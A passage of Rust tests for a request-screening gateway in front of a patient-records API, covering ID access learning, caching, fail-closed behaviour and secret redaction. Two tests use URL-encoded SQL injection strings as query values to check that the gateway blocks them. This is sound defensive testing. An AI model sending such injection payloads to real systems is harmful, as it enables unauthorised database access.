            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("fresh"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_renewed_credential_does_not_learn_a_reference_echoed_by_the_issuing_request() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // An earlier search sent P-0000077 as input; that exclusion ends with its own response.
        let search = judge
            .judge(
                &site,
                &get("/api/search", Some("q=P-0000077"), Some("alice"), 1_000),
            )
            .await;
        judge.observe(
            &site,
            &answered(&search, "/api/search", br#"{"results":[]}"#, "alice"),
        );
        // The request that issues the renewed credential sends P-0000099 as a reference, so its
        // own response must not teach P-0000099 to the new session, while P-0000077 from the
        // earlier request is learned.
        let renew = judge
            .judge(
                &site,
                &RequestFacts {
                    route: None,
                    request_headers: &[],
                    method_overrides: &[],
                    body_over_limit: false,
                    headers: &[],
                    method: "POST",
                    ..get(
                        "/api/session/renew",
                        Some("patientId=P-0000099"),
                        Some("alice"),
                        2_000,
                    )
                },
            )
            .await;
        assert!(renew.forward);
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: Some("alice"),
                client: "10.0.0.1",
                location: None,
                issued_credential: Some("renewed"),
                method: "POST",
                path: "/api/session/renew",
                status: 200,
                content_type: Some("application/json"),
                body: br#"{"patientId":"P-0000099","otherId":"P-0000077"}"#,
                now_ms: 2_001,
                sent: &renew.sent,
                typed: &renew.typed,
                echo: &renew.echo,
                skip_learning: renew.skip_learning,
                password: renew.password,
                delivery: Delivery::Answer,
            },
        );
        let allowed = judge
            .judge(
                &site,
                &get("/api/patients/P-0000077", None, Some("renewed"), 3_000),
            )
            .await;
        assert_eq!(allowed.record.decision_path, DecisionPath::FastAllow);
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("renewed"), 3_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), 3);
    }

    fn xml_post<'a>(
        path: &'a str,
        body: &'a [u8],
        credential: Option<&'a str>,
        now_ms: u64,
    ) -> RequestFacts<'a> {
        RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("text/xml"),
            body,
            ..get(path, None, credential, now_ms)
        }
    }

    #[tokio::test]
    async fn a_truncated_request_drops_token_echoes_and_skips_only_its_own_response_past_the_cap() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // Under the token cap: words in a `text/xml` body are not learned from its response, even
        // in an id-like field, while values the request did not send are learned.
        let xml_search = xml_post(
            "/api/search",
            b"<search><id>P-0000099</id></search>",
            Some("alice"),
            500,
        );
        let searched = judge.judge(&site, &xml_search).await;
        assert!(searched.forward);
        assert!(!searched.skip_learning);
        let observed = judge.observe(
            &site,
            &Observation {
                method: "POST",
                ..answered(
                    &searched,
                    "/api/search",
                    br#"{"id":"P-0000099","fresh_id":"P-0000088"}"#,
                    "alice",
                )
            },
        );
        assert_eq!(observed.new_values, 1);
        let fresh = judge
            .judge(
                &site,
                &get("/api/patients/P-0000088", None, Some("alice"), 600),
            )
            .await;
        assert_eq!(fresh.record.decision_path, DecisionPath::FastAllow);
        fake.answer("DENY", "BENIGN");
        let echoed = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 700),
            )
            .await;
        assert!(!echoed.forward);

        // Over the token cap: its own response teaches nothing, and the next response learns as usual.
        fake.answer("ALLOW", "BENIGN");
        let body = (0..=TOKENS_MAX)
            .map(|index| format!("<t>{index}</t>"))
            .collect::<Vec<_>>()
            .join(" ");
        let upload = xml_post("/api/import", body.as_bytes(), Some("alice"), 1_000);
        let imported = judge.judge(&site, &upload).await;
        assert!(imported.forward);
        assert!(imported.skip_learning);
        let upload_calls = fake.calls();
        let skipped = judge.observe(
            &site,
            &Observation {
                method: "POST",
                ..answered(
                    &imported,
                    "/api/import",
                    br#"{"items":[{"id":"P-0000042"}]}"#,
                    "alice",
                )
            },
        );
        assert_eq!(skipped.new_values, 0);
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000042", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), upload_calls + 1);

        // The next response is learned as usual.
        let later = judge.observe(
            &site,
            &shown(
                "/api/patients",
                br#"{"items":[{"id":"P-0000042"}]}"#,
                "alice",
            ),
        );
        assert_eq!(later.new_values, 1);
        let allowed = judge
            .judge(
                &site,
                &get("/api/patients/P-0000042", None, Some("alice"), 3_000),
            )
            .await;
        assert_eq!(allowed.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), upload_calls + 1);
    }

    #[tokio::test]
    async fn a_body_declared_as_text_that_the_origin_parses_teaches_its_echo_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // The gateway cannot read this body, but the origin parses it and echoes the id.
        let search = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("text/plain"),
            body: br#"{"patientId":"P-0000099"}"#,
            ..get("/api/search", None, Some("alice"), 1_000)
        };
        let searched = judge.judge(&site, &search).await;
        assert!(searched.forward);
        judge.observe(
            &site,
            &Observation {
                route: None,
                method: "POST",
                ..answered(
                    &searched,
                    "/api/search",
                    br#"{"patientId":"P-0000099","results":[]}"#,
                    "alice",
                )
            },
        );
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_truncated_body_with_a_json_escape_teaches_its_echo_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // The gateway cannot read this body as JSON, but the origin does, and it
        // decodes the escaped id before echoing it. The body is `{"patientId":"\u0050-0000099"}`.
        let search = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("text/plain"),
            body: b"{\"patientId\":\"\\u0050-0000099\"}",
            ..get("/api/search", None, Some("alice"), 1_000)
        };
        let searched = judge.judge(&site, &search).await;
        assert!(searched.forward);
        judge.observe(
            &site,
            &Observation {
                route: None,
                method: "POST",
                ..answered(
                    &searched,
                    "/api/search",
                    br#"{"patientId":"P-0000099","results":[]}"#,
                    "alice",
                )
            },
        );
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), 2);
    }

    /// Whether the origin's response `body` at `origin_path` lets the request to
    /// `path` pass without Jev. The session is new, so only this response counts.
    async fn fast_allowed(
        judge: &Judge<FakeJev>,
        site: &SiteSpec,
        session: &str,
        (origin_path, body): (&str, &[u8]),
        path: &str,
    ) -> bool {
        confirm(judge, site, session);
        judge.observe(site, &shown(origin_path, body, session));
        let verdict = judge
            .judge(site, &get(path, None, Some(session), 1_000))
            .await;
        verdict.forward && verdict.record.decision_path == DecisionPath::FastAllow
    }

    #[tokio::test]
    async fn a_declared_field_kind_decides_which_path_a_value_unlocks() {
        // The rows of docs/field-kinds-design.md section 3, where `doc_id` names a doctor.
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let everywhere = site(
            r#","mode":"enforce","advanced":{"field_kinds":[{"field":"doc_id","kind":"doctor"}]}"#,
        );
        // The declaration's name and kind are written differently; both still match.
        let appointments = site(
            r#","mode":"enforce","advanced":{"field_kinds":[{"field":"DocID","kind":"doctors","in":["/api/appointments*"]}]}"#,
        );
        let appointment = ("/api/appointments", br#"{"doc_id":2}"#.as_slice());
        // A: the appointment's doc_id is a doctor, so the doctor path passes.
        assert!(fast_allowed(&judge, &everywhere, "a", appointment, "/doctor/2").await);
        assert!(fast_allowed(&judge, &appointments, "a2", appointment, "/doctor/2").await);
        // B: a document id from the documents list is not a doctor.
        let documents = ("/api/docs", br#"{"id":5}"#.as_slice());
        assert!(!fast_allowed(&judge, &everywhere, "b", documents, "/doctor/5").await);
        // C: the declared doctor is not a document.
        assert!(!fast_allowed(&judge, &everywhere, "c", appointment, "/docs/2").await);
        // D: a record's doc_id names a document. Without a scope the declaration
        // makes it a doctor everywhere; the scope is what keeps it out of doctor paths.
        let record = (
            "/api/records/7",
            br#"{"attachments":{"doc_id":5}}"#.as_slice(),
        );
        assert!(fast_allowed(&judge, &everywhere, "d", record, "/doctor/5").await);
        assert!(!fast_allowed(&judge, &appointments, "d2", record, "/doctor/5").await);
        // D': on a document path the record's id is a document again.
        assert!(!fast_allowed(&judge, &everywhere, "d3", record, "/docs/5").await);
        assert!(fast_allowed(&judge, &appointments, "d4", record, "/docs/5").await);
    }

    #[tokio::test]
    async fn a_declared_kind_on_a_query_key_decides_by_the_key() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let plain = site(r#","mode":"enforce""#);
        let declared = site(
            r#","mode":"enforce","advanced":{"field_kinds":[{"field":"doc","kind":"doctor"}]}"#,
        );
        let scheduled = site(
            r#","mode":"enforce","advanced":{"field_kinds":[{"field":"doc","kind":"doctor","in":["/api/schedule*"]}]}"#,
        );
        // Without a declaration the abbreviated `doc` names a document, not a doctor.
        judge.observe(&plain, &shown("/api/home", br#"{"doctor_id":2}"#, "plain"));
        let verdict = judge
            .judge(
                &plain,
                &get("/doctor/2", Some("doc=2"), Some("plain"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
        // With the declaration the key names a doctor, so the value passes.
        judge.observe(
            &declared,
            &shown("/api/home", br#"{"doctor_id":2}"#, "declared"),
        );
        let verdict = judge
            .judge(
                &declared,
                &get("/doctor/2", Some("doc=2"), Some("declared"), 1_000),
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        // A scope limited to schedule paths does not cover this request's path.
        judge.observe(
            &scheduled,
            &shown("/api/home", br#"{"doctor_id":2}"#, "scheduled"),
        );
        let verdict = judge
            .judge(
                &scheduled,
                &get("/doctor/2", Some("doc=2"), Some("scheduled"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_path_id_is_judged_by_the_route_word_before_it() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "doctor-a");
        judge.observe(
            &site,
            &shown(
                "/api/doctors",
                br#"[{"id":7,"name":"Dr A"},{"id":9,"name":"Dr B"}]"#,
                "doctor-a",
            ),
        );
        let verdict = judge
            .judge(&site, &get("/api/doctors/9", None, Some("doctor-a"), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        // Under `files` the 9 is a file id, which no doctor list showed.
        let verdict = judge
            .judge(
                &site,
                &get("/api/doctors/7/files/9", None, Some("doctor-a"), 2_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_bare_id_is_judged_by_its_object_or_the_route_word_at_the_end() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "bare");
        judge.observe(
            &site,
            &shown(
                "/api/doctors",
                br#"[{"id":7,"name":"Dr A"},{"id":9,"name":"Dr B"}]"#,
                "bare",
            ),
        );
        // `?id=9` on a file path names the file the path addresses, so doctor 9 does not pass.
        let verdict = judge
            .judge(
                &site,
                &get("/api/doctors/7/files", Some("id=9"), Some("bare"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
        // On the doctors path the same key names a doctor, and 9 is one.
        let verdict = judge
            .judge(
                &site,
                &get("/api/doctors", Some("id=9"), Some("bare"), 2_000),
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        // A bare body id takes the file as well, but a doctor named by its parent passes.
        let body_id = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: br#"{"id":9}"#,
            ..get("/api/doctors/7/files", None, Some("bare"), 3_000)
        };
        assert!(!judge.judge(&site, &body_id).await.forward);
        assert_eq!(fake.calls(), 2);
        let nested = RequestFacts {
            body: br#"{"doctor":{"id":9}}"#,
            now_ms: 4_000,
            ..body_id
        };
        let verdict = judge.judge(&site, &nested).await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 2);
        // A document id under `doc` is a document wherever the record is.
        judge.observe(
            &site,
            &shown("/api/docs", br#"[{"id":5,"title":"Consent"}]"#, "bare"),
        );
        let record = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: br#"{"doc":{"id":5}}"#,
            ..get("/api/records", None, Some("bare"), 5_000)
        };
        let verdict = judge.judge(&site, &record).await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_bare_id_in_a_file_list_is_a_file_not_a_doctor() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "files");
        // The bare ids of doctor 7's file list are files, whatever the path also names.
        judge.observe(
            &site,
            &shown(
                "/api/doctors/7/files",
                br#"[{"id":8,"name":"a.pdf"},{"id":9,"name":"b.pdf"}]"#,
                "files",
            ),
        );
        // Doctor 9 was never shown as a doctor, so the doctor path does not pass.
        let verdict = judge
            .judge(&site, &get("/api/doctors/9", None, Some("files"), 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
        // The file 9 passes on a file path, as the list showed it.
        let verdict = judge
            .judge(&site, &get("/api/files/9", None, Some("files"), 2_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a6_a_share_redemption_seeds_the_context() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let redeem = Observation {
            route: None,
            request_id: RID,
            unread: None,
            would_block: false,
            credential: Some("bob"),
            client: "10.0.0.1",
            location: None,
            issued_credential: None,
            method: "GET",
            path: "/share/CODE",
            status: 200,
            content_type: Some("application/json"),
            body: br#"{"patient":{"id":"P-0000001"}}"#,
            now_ms: 0,
            sent: &[],
            typed: &[],
            echo: &[],
            skip_learning: false,
            password: false,
            delivery: Delivery::Answer,
        };
        judge.observe(&site, &redeem);
        let verdict = judge
            .judge(
                &site,
                &get("/api/patients/P-0000001", None, Some("bob"), 1_000),
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a7_without_a_redemption_the_same_request_is_judged() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let verdict = judge
            .judge(
                &site(r#","mode":"enforce""#),
                &get("/api/patients/P-0000001", None, Some("bob"), 0),
            )
            .await;
        assert!(!verdict.forward);
    }

    #[tokio::test]
    async fn b2_attack_content_is_blocked_even_for_seen_ids() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "ATTACK");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(
                &site,
                &get(
                    "/api/patients/7",
                    Some("q=1%27%20OR%20%271%27%3D%271"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn an_allow_made_under_the_old_object_map_is_not_reused_under_a_new_one() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let query = Some("q=%E6%82%A3%E8%80%85");
        confirm(&judge, &site(r#","mode":"enforce""#), "alice");
        let first = judge
            .judge(
                &site(r#","mode":"enforce""#),
                &get("/api/search", query, Some("alice"), 0),
            )
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let mapped = site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"}],
                "slots":[{"key":"GET /doctor/{id} path[1]","class":"doctor","source":"admin"}]}"#,
        );
        let second = judge
            .judge(&mapped, &get("/api/search", query, Some("alice"), 1_000))
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn b1_benign_input_passes_and_is_cached_for_the_same_request() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let first = judge
            .judge(
                &site,
                &get(
                    "/api/search",
                    Some("q=%E6%82%A3%E8%80%85"),
                    Some("alice"),
                    0,
                ),
            )
            .await;
        assert!(first.forward);
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(
                &site,
                &get(
                    "/api/search",
                    Some("q=%E6%82%A3%E8%80%85"),
                    Some("alice"),
                    60_000,
                ),
            )
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(fake.calls(), 1);
        let third = judge
            .judge(
                &site,
                &get(
                    "/api/search",
                    Some("q=%E6%82%A3%E8%80%85"),
                    Some("alice"),
                    700_000,
                ),
            )
            .await;
        assert_eq!(third.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn denials_are_never_cached() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        for now in [0, 1_000] {
            judge
                .judge(&site, &get("/api/patients/D4411", None, Some("alice"), now))
                .await;
        }
        assert_eq!(fake.calls(), 2);
        fake.answer("ALLOW", "BENIGN");
        let verdict = judge
            .judge(
                &site,
                &get("/api/patients/D4411", None, Some("alice"), 2_000),
            )
            .await;
        assert!(verdict.forward);
    }

    #[tokio::test]
    async fn c1_c2_unavailable_jev_follows_the_site_policy() {
        let fake = FakeJev::new();
        fake.fail(JevFailure::Timeout);
        let judge = judge(&fake);
        confirm(&judge, &site(r#","mode":"enforce""#), "alice");
        let denied = judge
            .judge(
                &site(r#","mode":"enforce""#),
                &get("/api/patients/D4411", None, Some("alice"), 0),
            )
            .await;
        assert!(!denied.forward);
        let record = denied.record;
        assert_eq!(record.decision_path, DecisionPath::JevUnavailable);
        assert_eq!(record.jev.unwrap().failure.as_deref(), Some("JEV_TIMEOUT"));
        let allowed = judge
            .judge(
                &site(r#","mode":"enforce","on_jev_unavailable":"allow""#),
                &get("/api/patients/D4411", None, Some("alice"), 0),
            )
            .await;
        assert!(allowed.forward);
        assert_eq!(allowed.record.outcome, Outcome::Unjudged);
    }

    #[tokio::test]
    async fn unknown_answers_count_as_unavailable() {
        let fake = FakeJev::new();
        fake.answer("UNKNOWN", "BENIGN");
        let judge = judge(&fake);
        confirm(&judge, &site(r#","mode":"enforce""#), "alice");
        let verdict = judge
            .judge(
                &site(r#","mode":"enforce""#),
                &get("/api/patients/D4411", None, Some("alice"), 0),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(
            verdict.record.jev.unwrap().failure.as_deref(),
            Some("JEV_UNKNOWN")
        );
    }

    #[tokio::test]
    async fn c3_observe_mode_forwards_but_records_would_block() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        confirm(&judge, &site(""), "alice");
        let verdict = judge
            .judge(
                &site(""),
                &get("/api/patients/D4411", None, Some("alice"), 0),
            )
            .await;
        assert!(verdict.forward);
        let record = verdict.record;
        assert_eq!(
            (record.decision_path, record.outcome),
            (DecisionPath::JevDeny, Outcome::WouldBlock)
        );
    }

    #[tokio::test]
    async fn a_response_to_a_request_that_would_be_refused_teaches_nothing() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        let refused = judge
            .judge(&site, &get("/api/patients/D4411", None, Some("alice"), 0))
            .await;
        assert!(refused.forward);
        assert_eq!(refused.record.outcome, Outcome::WouldBlock);
        let observed = judge.observe(
            &site,
            &Observation {
                would_block: true,
                sent: &refused.sent,
                typed: &refused.typed,
                echo: &refused.echo,
                skip_learning: refused.skip_learning,
                password: refused.password,
                delivery: Delivery::Answer,
                ..list_response("alice", 1_000)
            },
        );
        assert_eq!(observed.new_values, 0);
        assert_eq!(observed.skip, Some(Skip::WouldBlock));
        assert!(observed.after_would_block);
        let later = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 2_000))
            .await;
        assert_ne!(later.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn the_same_response_is_learned_when_the_request_would_not_be_refused() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        let refused = judge
            .judge(&site, &get("/api/patients/D4411", None, Some("alice"), 0))
            .await;
        let observed = judge.observe(
            &site,
            &Observation {
                sent: &refused.sent,
                typed: &refused.typed,
                echo: &refused.echo,
                skip_learning: refused.skip_learning,
                password: refused.password,
                delivery: Delivery::Answer,
                ..list_response("alice", 1_000)
            },
        );
        assert!(observed.new_values > 0);
        assert_eq!(observed.skip, None);
        assert!(!observed.after_would_block);
        let later = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 2_000))
            .await;
        assert_eq!(later.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn a_refused_login_that_issues_a_credential_gives_its_session_nothing_seen() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        let login = RequestFacts {
            route: None,
            request_headers: &[],
            method: "POST",
            path: "/login",
            content_type: Some("application/json"),
            body: br#"{"username":"alice","password":"hunter2"}"#,
            ..get("/login", None, None, 1_000)
        };
        let judged = judge.judge(&site, &login).await;
        assert!(judged.forward);
        let observed = judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: true,
                credential: None,
                client: "10.0.0.1",
                location: None,
                issued_credential: Some("fresh"),
                method: "POST",
                path: "/login",
                status: 200,
                content_type: Some("application/json"),
                body: br#"{"userId":"P-0000099","token":"t"}"#,
                now_ms: 1_001,
                sent: &judged.sent,
                typed: &judged.typed,
                echo: &judged.echo,
                skip_learning: judged.skip_learning,
                password: judged.password,
                delivery: Delivery::Answer,
            },
        );
        assert_eq!(observed.skip, Some(Skip::WouldBlock));
        assert!(observed.issued_session.is_some());
        assert_eq!(observed.new_values, 0);
        assert!(!observed.entry_passed);
        // The refused response starts no session for the credential it issued (docs/07 section 7.4.6): the
        // request that uses it is judged as no credential, so Jev is not asked.
        let calls = fake.calls();
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("fresh"), 2_000),
            )
            .await;
        assert_eq!(object.record.decision_path, DecisionPath::NoSession);
        assert_eq!(fake.calls(), calls);
    }

    #[tokio::test]
    async fn a_refused_anonymous_entry_response_is_not_learned_by_its_address() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        // A sign-up page: no credential yet, the origin shows the new id.
        let sign_up = |client| RequestFacts {
            route: None,
            request_headers: &[],
            client,
            ..get("/api/patients", Some("id=7"), None, 5_000)
        };
        let blind = judge.judge(&site, &sign_up("10.0.0.9")).await;
        assert_eq!(blind.record.outcome, Outcome::WouldBlock);
        let observed = judge.observe(
            &site,
            &Observation {
                would_block: true,
                credential: None,
                client: "10.0.0.9",
                ..list_response("unused", 1_000)
            },
        );
        assert_eq!(observed.new_values, 0);
        assert_eq!(observed.skip, Some(Skip::WouldBlock));
        let shown = judge.judge(&site, &sign_up("10.0.0.9")).await;
        assert_ne!(shown.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn a_refused_json_login_is_not_held_and_its_token_learns_nothing() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(
            r#","mode":"observe","advanced":{"field_kinds":[{"field":"bid","kind":"basket"}]}"#,
        );
        let body = login_body(LOGIN_TOKEN, 6);
        let login = judge.observe(
            &site,
            &Observation {
                would_block: true,
                ..json_login(body.as_bytes(), "10.0.0.1", 0)
            },
        );
        assert_eq!(login.pending_values, None);
        assert_eq!(login.skip, Some(Skip::WouldBlock));
        assert_eq!(login.new_values, 0);
        // The token's session was not set up from the values of the refused login.
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 1))
            .await;
        assert!(
            entry
                .record
                .trace
                .session
                .as_ref()
                .is_none_or(|session| session.login_request_id.is_none())
        );
        let own = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 2))
            .await;
        assert_ne!(own.record.decision_path, DecisionPath::FastAllow);
        // The address context learned nothing from it either.
        let anon = judge
            .judge(
                &site,
                &RequestFacts {
                    client: "10.0.0.1",
                    ..get("/api/patients", Some("id=6"), None, 3)
                },
            )
            .await;
        assert_ne!(anon.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn a_refused_response_leaves_no_trace_in_a_live_session() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        confirm(&judge, &site, "alice");
        let refused = judge.observe(
            &site,
            &Observation {
                would_block: true,
                path: "/api/home",
                ..list_response("alice", 1_000)
            },
        );
        assert!(!refused.entry_passed);
        assert_eq!(refused.new_values, 0);
        assert_eq!(refused.values, 0);
        assert!(refused.fingerprints.is_empty());
        assert!(refused.shape.is_none());
        assert!(refused.exposure.is_none());
        // The same response, not refused, passes the entry for the first time: the refused one kept
        // nothing.
        let learned = judge.observe(
            &site,
            &Observation {
                path: "/api/home",
                ..list_response("alice", 2_000)
            },
        );
        assert!(learned.entry_passed);
        assert!(learned.new_values > 0);
    }

    #[tokio::test]
    async fn a_refused_redirect_and_bypass_keep_their_skip_reasons() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"observe""#);
        let redirect = judge.observe(
            &site,
            &Observation {
                would_block: true,
                credential: None,
                issued_credential: Some("fresh"),
                status: 302,
                path: "/login",
                ..list_response("x", 1_000)
            },
        );
        assert_eq!(redirect.skip, Some(Skip::Status));
        assert!(redirect.issued_session.is_some());
        let bypass = judge.observe(
            &site,
            &Observation {
                would_block: true,
                path: "/static/app.js",
                ..list_response("alice", 1_000)
            },
        );
        assert_eq!(bypass.skip, Some(Skip::Bypass));
        let failed = judge.observe(
            &site,
            &Observation {
                would_block: true,
                status: 500,
                ..list_response("alice", 1_000)
            },
        );
        assert_eq!(failed.skip, Some(Skip::Status));
    }

    #[tokio::test]
    async fn c4_secrets_never_reach_jev() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        let login = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            path: "/login",
            content_type: Some("application/json"),
            body: br#"{"username":"alice","password":"hunter2"}"#,
            ..get("/login", None, None, 0)
        };
        let verdict = judge.judge(&site, &login).await;
        assert!(verdict.forward);
        {
            let sent = fake.sent.lock().unwrap();
            assert!(
                !sent[0].contains("hunter2")
                    && sent[0].contains("alice")
                    && sent[0].contains("<redacted>")
            );
        }
        confirm(&judge, &site, "SECRETCOOKIE");
        let cookie_in_query = get("/api/x", Some("next=SECRETCOOKIE"), Some("SECRETCOOKIE"), 1);
        judge.judge(&site, &cookie_in_query).await;
        assert!(!fake.sent.lock().unwrap()[1].contains("SECRETCOOKIE"));
    }

    #[tokio::test]
    async fn a_clean_entry_request_without_a_session_is_judged_once() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let poll = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "GET",
            path: "/login",
            query: Some("name=Score%20Board"),
            ..get("/login", None, None, 0)
        };
        for index in 0..(ADDRESS_CALLS_PER_MINUTE * 2) {
            let at = RequestFacts {
                route: None,
                request_headers: &[],
                method_overrides: &[],
                body_over_limit: false,
                headers: &[],
                now_ms: 1_000 + u64::from(index),
                ..poll
            };
            let verdict = judge.judge(&site, &at).await;
            assert!(verdict.forward, "poll {index}");
        }
        assert_eq!(fake.calls(), 1);
        // The injection that follows still reaches Jev with budget left.
        fake.answer("ALLOW", "ATTACK");
        let attack = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            query: Some("name=%27%20OR%201%3D1--"),
            now_ms: 9_000,
            ..poll
        };
        let verdict = judge.judge(&site, &attack).await;
        assert!(!verdict.forward);
